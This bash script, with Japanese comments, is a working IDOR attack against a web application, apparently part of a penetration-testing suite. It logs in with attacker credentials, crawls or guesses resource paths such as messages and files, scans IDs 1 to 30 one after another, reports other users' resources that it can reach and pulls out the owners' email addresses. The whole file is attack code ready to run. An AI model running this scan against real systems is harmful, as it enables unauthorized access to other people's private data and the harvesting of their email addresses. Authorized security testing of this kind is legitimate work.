#!/bin/bash
# IDOR: 他ユーザーのリソースを不正閲覧
# クロールで発見した /{resource}/{id} パターンのURLを対象に連番スキャン

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== IDOR ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールでリソースURLのパターンを発見
log "Step1: サイトをクロールしてIDを含むURLパターンを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

# /something/{数字} のパターンを抽出してリソース種別を特定
log "Step2: ID付きURLパターンを抽出..."
ID_PATTERNS=$(grep -oP '^/[a-z-]+(?=/\d)' "$DISCOVERED_URLS" 2>/dev/null | sort -u)
if [ -z "$ID_PATTERNS" ]; then
    # クロールで見つからなければよくあるパターンを試す
    log "クロールで未発見。よくあるリソースパスを試行..."
    CANDIDATE_RESOURCES=("/daily-reports" "/messages" "/files" "/contacts" "/tasks" "/calendar/events" "/workflow/applications" "/bulletin/posts")
    for res in "${CANDIDATE_RESOURCES[@]}"; do
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL${res}")
        if [ "$CODE" = "200" ]; then
            ok "リソース発見: $res"
            ID_PATTERNS="$ID_PATTERNS $res"
        fi
        sleep 0.2
    done
else
    ok "クロールで発見したリソースパターン:"
    echo "$ID_PATTERNS"
fi
sleep_delay

# Step3: 各リソースパスで自分がアクセスできるIDを確認してから連番スキャン
for resource in $ID_PATTERNS; do
    log "Step3: IDORスキャン開始: $resource/{id}"

    # 自分のリソース一覧からIDを取得（ベースライン）
    MY_LIST=$(get "$resource")
    MY_IDS=$(echo "$MY_LIST" | grep -oP "${resource}/\K\d+" | sort -u | head -3)
    if [ -n "$MY_IDS" ]; then
        ok "自分がアクセスできるID: $(echo "$MY_IDS" | tr '\n' ' ')"
    fi

    # 連番スキャン
    FOUND=0
    for id in $(seq 1 30); do
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL${resource}/$id")
        if [ "$CODE" = "200" ]; then
            # 自分のIDでないものがアクセスできればIDOR
            IS_MINE=0
            for mine in $MY_IDS; do [ "$mine" = "$id" ] && IS_MINE=1 && break; done
            if [ "$IS_MINE" = "0" ]; then
                BODY=$(get "${resource}/$id")
                OWNER=$(echo "$BODY" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | grep -v "$EMAIL" | head -1)
                ok "IDOR: 他ユーザーのリソースにアクセス成功 ${resource}/$id (所有者: $OWNER)"
                FOUND=$((FOUND + 1))
            fi
        fi
        sleep 0.2
    done
    ok "$resource: $FOUND 件の他ユーザーリソースにアクセス成功"
    sleep_delay
done

log "IDOR 攻撃完了"
